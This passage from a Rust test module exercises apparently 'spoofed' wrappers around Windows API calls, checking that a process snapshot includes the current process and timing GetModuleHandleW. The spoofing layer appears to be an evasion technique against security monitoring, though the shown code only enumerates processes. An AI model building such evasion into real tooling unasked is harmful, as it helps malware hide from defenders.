        use windows_sys::Win32::Foundation::CloseHandle;
        use windows_sys::Win32::System::Diagnostics::ToolHelp::{
            PROCESSENTRY32W, TH32CS_SNAPPROCESS,
        };

        let start = Instant::now();
        for _ in 0..8 {
            assert!(!get_module_handle_w(ptr::null()).is_null());
        }
        let per_module = start.elapsed() / 8;

        let snapshot = unsafe { create_toolhelp32_snapshot(TH32CS_SNAPPROCESS, 0) };
        assert!(!snapshot.is_null(), "spoofed CreateToolhelp32Snapshot failed");
        let mut entry: PROCESSENTRY32W = unsafe { std::mem::zeroed() };
        entry.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
        let mut found = false;
        if unsafe { process32_first_w(snapshot, &mut entry) } != 0 {
            loop {
                if entry.th32ProcessID == std::process::id() {
                    found = true;
                    break;
                }
                if unsafe { process32_next_w(snapshot, &mut entry) } == 0 {
                    break;
                }
            }
        }
        let _ = unsafe { CloseHandle(snapshot) };
        assert!(found, "spoofed Toolhelp enumeration must include the current process");
        eprintln!("diag: spoofed GetModuleHandleW avg = {per_module:?}");
    }
}
